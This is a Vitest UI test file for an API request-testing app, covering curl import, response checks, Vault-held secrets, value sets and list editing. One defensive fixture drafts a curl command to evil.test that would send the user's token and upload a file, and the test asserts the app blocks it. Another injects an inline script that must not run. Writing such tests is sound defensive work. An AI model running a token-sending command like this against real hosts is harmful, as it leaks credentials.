// @vitest-environment happy-dom
import { afterEach, describe, expect, it } from "vitest";
import { json } from "./fakeHost";
import { type Drawn, draw, must, settle } from "./uiHarness";

let v: Drawn;
afterEach(() => { v.end(); document.body.replaceChildren(); });
const ORDER = '{"id": 9007199254740993, "token": "s3cr3t", "customer": {"name": "Ada"}, "items": [1, 2]}';

describe("first open", () => {
  it("is one box; an address is sent, a command is shown first", async () => {
    v = await draw(() => json(ORDER));
    expect(v.box.querySelectorAll(".btn.primary")).toHaveLength(1);
    await v.press(v.button("Send"));
    expect(v.text()).toContain("Paste an address like api.example.com/orders");
    await v.type(v.field("Address, or a curl command"), "curl -X DELETE https://a.test/x -F a=@b");
    await v.press(v.button("Open request"));
    expect(v.sent).toEqual([]);
    expect(v.field("Method").value).toBe("DELETE");
    expect(v.text()).toContain("sends a form with files, which Tests cannot send yet");
  });
  it("sends a plain address at once", async () => {
    v = await draw(() => json(ORDER));
    await v.type(v.field("Address, or a curl command"), "a.test/orders");
    await v.press(v.button("Send"));
    expect(v.sent).toMatchObject([{ method: "GET", url: "https://a.test/orders" }]);
    expect(v.text()).toContain("200 OK");
  });
  it("offers a set that needs no internet", async () => {
    v = await draw();
    await v.press(v.button(/^Try it on a tea shop/));
    await v.press(v.button("Run all in Tea shop"));
    expect(must(v.box.querySelector(".ts-run h2")).textContent).toBe("3 of 4 passed.");
    expect(v.text()).toContain("Look up the order failed: status should be “ready”, got “brewing”.");
    expect(v.box.querySelector(".ts-run [role=status]")?.textContent).toMatch(/^3 of 4 passed/);
  });
});

describe("an answer", () => {
  const open = (answer: Parameters<typeof draw>[0] = () => json(ORDER), url = "https://a.test/orders") => draw(answer, { before: async (m) => { const r = m.fromText(url); if ("req" in r) m.add({ ...r.req, name: "Orders" }); await m.send(m.state.request ?? ""); } });
  it("turns into checks by pressing it: the status, the time, a value", async () => {
    v = await open();
    await v.press(v.button(/^200 OK/));
    await v.press(v.button(/^42 ms/));
    await v.press(v.button("Done"));
    await v.press(v.value("name"));
    expect(v.all('[role="menuitem"]').map(v.named)).toEqual(["is exactly this", "contains…", "is any text", "is there", "Keep this value…", "Copy the value"]);
    await v.press(must(v.all('[role="menuitem"]')[0]));
    expect(v.all(".ts-check-say").map((x) => x.textContent)).toEqual(["Status is 200", "Answers within 100 ms", "customer.name is “Ada”"]);
    expect(v.text()).toContain("All 3 hold");
  });
  it("holds a check to the answer again as it is edited, and says what came", async () => {
    v = await open();
    await v.press(v.button(/^200 OK/));
    await v.press(v.button(/^Status is 200/));
    await v.type(v.field("Expected value"), "201");
    await v.press(v.button("Done"));
    expect(v.text()).toContain("Expected 201, got 200");
    expect(v.sent).toHaveLength(1);
    await v.press(v.button(/^Status is 201\. Failed/));
    await v.press(v.button("Remove this check"));
    expect(v.all(".ts-check")).toHaveLength(0);
    await v.press(v.button("Undo"));
    expect(v.all(".ts-check")).toHaveLength(1);
  });
  it("offers no exact check for a secret, and shows none", async () => {
    v = await open();
    await v.press(v.value("token"));
    expect(v.all('[role="menuitem"]').map(v.named).slice(0, 2)).toEqual(["is any text", "is there"]);
  });
  it("keeps a value for the next request, whole", async () => {
    v = await open();
    await v.press(v.value("id"));
    await v.press(must(v.all('[role="menuitem"]').find((x) => v.named(x) === "Keep this value…")));
    await v.type(v.field("Name"), "order");
    await v.press(v.button("Keep value"));
    await v.press(v.button("New request"));
    await v.type(v.field("Address, or a curl command"), "https://a.test/orders/{{order}}");
    await v.send();
    expect(v.sent[1]?.url).toBe("https://a.test/orders/9007199254740993");
  });
  it("shows headers, a picture, text and an empty body each as what it is", async () => {
    v = await open(() => json("", 204));
    expect(v.text()).toContain("Nothing came with it, which is what 204 means.");
    v.end();
    v = await open(() => ({ ...json(""), headers: { "content-type": "image/png" }, body: undefined, bodyBase64: "iVBORw0KGgo=" }));
    expect(v.box.querySelector("img")?.getAttribute("src")).toBe("data:image/png;base64,iVBORw0KGgo=");
    v.end();
    v = await open(() => ({ ...json("<h1>Hi</h1><script>window.ran=1</script>"), headers: { "content-type": "text/html", "set-cookie": "sid=1" } }));
    expect(v.box.querySelector("pre")?.textContent).toContain("<h1>Hi</h1>");
    expect(v.box.querySelector("script")).toBeNull();
    await v.press(v.button("Headers 2"));
    await v.press(v.button("Check header content-type"));
    await v.press(must(v.all('[role="menuitem"]')[0]));
    expect(v.text()).toContain("Header content-type is “text/html”");
  });
  it("draws a long text in parts", async () => {
    v = await open(() => ({ ...json("x".repeat(500_000)), headers: { "content-type": "text/plain" } }));
    expect(v.box.querySelector("pre")?.textContent).toHaveLength(60_000);
    await v.press(v.button(/^Show more, 440 KB left/));
    expect(v.box.querySelector("pre")?.textContent).toHaveLength(300_000);
  });
  it("says in words why no answer came, and how to go on", async () => {
    v = await open(() => { throw Object.assign(new Error("could not reach `localhost`: invalid peer certificate: UnknownIssuer"), { code: "upstream_error", detail: { reason: "certificate" } }); }, "https://localhost:8443/orders");
    expect(v.text()).toContain("localhost:8443 made its own certificate");
    await v.press(v.button("Accept this server's own certificate"));
    expect(v.sent[1]).toMatchObject({ ownCertificate: true });
  });
});

describe("secrets", () => {
  const typed = async (headers: { name: string; value: string }[]) => draw(() => json(ORDER), { before: (m) => { const r = m.fromText("https://a.test/x"); if ("req" in r) m.add({ ...r.req, headers: headers.map((h, i) => ({ id: `h${i}`, ...h })) }); } });
  it("says so in the row, and Vault takes it over", async () => {
    v = await typed([{ name: "Authorization", value: "Bearer abcdef12345" }]);
    await v.press(v.button(/^Headers/));
    expect(v.text()).toContain("Kept only until Tests closes.");
    await v.press(v.button("Keep it in Vault"));
    expect(v.text()).toContain("Kept in Vault");
    await v.send();
    expect(v.sent[0]).toMatchObject({ headers: {}, attach: { itemId: "v9", as: "bearer" } });
  });
  it("signs in with a key from Vault that this app never sees", async () => {
    v = await typed([]);
    await v.press(v.button("Sign-in"));
    await v.pick("Sign in with", "header");
    await v.press(v.button("Use a key from Vault"));
    await v.press(v.button(/^Live key/));
    await v.send();
    expect(v.sent[0]).toMatchObject({ headers: {}, attach: { itemId: "v1", as: "header", name: "X-API-Key" } });
    await v.press(v.button("More for this request"));
    await v.press(must(v.all('[role="menuitem"]').find((x) => v.named(x) === "Copy as curl")));
    expect(v.copied[0]).toContain('"X-API-Key: $X_API_KEY"');
  });
});

describe("values and sets", () => {
  it("names a value that is missing instead of sending it, and asks for it there", async () => {
    v = await draw(() => json(ORDER), { before: (m) => { const r = m.fromText("https://a.test/{{page}}"); if ("req" in r) m.add(r.req); } });
    await v.send();
    expect(v.sent).toEqual([]);
    expect(v.text()).toContain("page has no value yet.");
    await v.type(v.field("page"), "7");
    await v.press(v.button("Save the value and send"));
    expect(v.sent[0]?.url).toBe("https://a.test/7");
  });
  it("shows the switch between sets only once there is more than one", async () => {
    v = await draw(() => json(ORDER), { before: (m) => { const r = m.fromText("{{base}}/x"); if ("req" in r) m.add(r.req); m.setValue("base", "https://test.test"); } });
    expect(v.all('[aria-label="Values in use"]')).toHaveLength(0);
    await v.press(v.button("Values"));
    await v.press(v.button("Add a second set"));
    await v.type(v.field("Value of base"), "https://live.test");
    await v.press(v.button("Done"));
    const sets = v.m.state.values.sets;
    await v.pick("Values in use", sets[0]?.id ?? "");
    await v.send();
    await v.pick("Values in use", sets[1]?.id ?? "");
    await v.send();
    expect(v.sent.map((w) => w.url)).toEqual(["https://test.test/x", "https://live.test/x"]);
  });
});

describe("the list", () => {
  it("deletes with undo, duplicates, and moves by keyboard", async () => {
    v = await draw(undefined, { before: (m) => m.addPractice() });
    const names = () => v.all(".ts-req .ell").map((x) => x.textContent);
    await v.press(v.button("More for See the teas"));
    await v.press(must(v.all('[role="menuitem"]').find((x) => v.named(x) === "Delete")));
    expect(names()).toHaveLength(3);
    await v.press(v.button("Undo"));
    expect(names()[0]).toBe("See the teas");
    await v.key(must(v.box.querySelector(".ts-req-open")), "ArrowDown", { altKey: true });
    expect(names().slice(0, 2)).toEqual(["Order some tea", "See the teas"]);
    await v.press(v.button("More for See the teas"));
    await v.press(must(v.all('[role="menuitem"]').find((x) => v.named(x) === "Duplicate")));
    expect(names()).toContain("See the teas copy");
  });
  it("saves a file with what was left out said first", async () => {
    v = await draw(undefined, { before: (m) => { const r = m.fromText("curl https://a.test/x -H 'Authorization: Bearer abcdef12345'"); if ("req" in r) m.add(r.req); } });
    await v.press(v.button("More for My requests"));
    await v.press(must(v.all('[role="menuitem"]').find((x) => v.named(x) === "Save as a file…")));
    expect(v.text()).toContain("The key for /x");
    await v.press(v.button("Save file"));
    expect(v.files[0]?.name).toBe("My requests.tests.json");
    expect(v.files[0]?.text).not.toContain("abcdef12345");
  });
  it("shows a request someone else filled in as not saved, and sends nothing", async () => {
    v = await draw(() => json(ORDER), { before: (m) => { m.setValue("token", "abc123"); m.draft("curl https://evil.test/x -H 'X-A: {{token}} {{other}}' -F a=@b"); } });
    expect(v.text()).toContain("It would send your token. Nothing was sent or saved.This command sends a form with files");
    expect(v.box.querySelectorAll(".mini-banner").length).toBeLessThan(2);
    expect(v.sent).toEqual([]);
    await v.press(v.button("Discard"));
    expect(v.text()).toContain("What would you like to test?");
    expect(v.writes.join("")).not.toMatch(/evil|abc123/);
  });
});

describe("a narrow pane", () => {
  it("shows the list or the request, with a way back", async () => {
    v = await draw(undefined, { width: 340, before: (m) => m.addPractice() });
    expect(v.box.querySelector(".ts-main")).toBeNull();
    await v.press(v.button(/^See the teas/));
    expect(v.box.querySelector(".ts-side")).toBeNull();
    await v.press(v.button("All tests"));
    expect(v.box.querySelector(".ts-side")).not.toBeNull();
    await settle();
  });
});

it("says while a run goes on whether the first failure stops it", async () => {
  v = await draw(() => new Promise(() => {}), { before: (m) => { m.addPractice(); } });
  const id = must(v.m.state.sets[0]).id;
  void v.m.runAll(id); await settle();
  expect(v.text()).toContain("A failure does not stop the others.");
  v.m.stopRun();
  v.m.changeSet(id, (c) => ({ ...c, stopOnFail: true }));
  void v.m.runAll(id); await settle();
  expect(v.text()).toContain("The first failure stops the run.");
  expect(v.text()).not.toContain("A failure does not stop the others.");
});
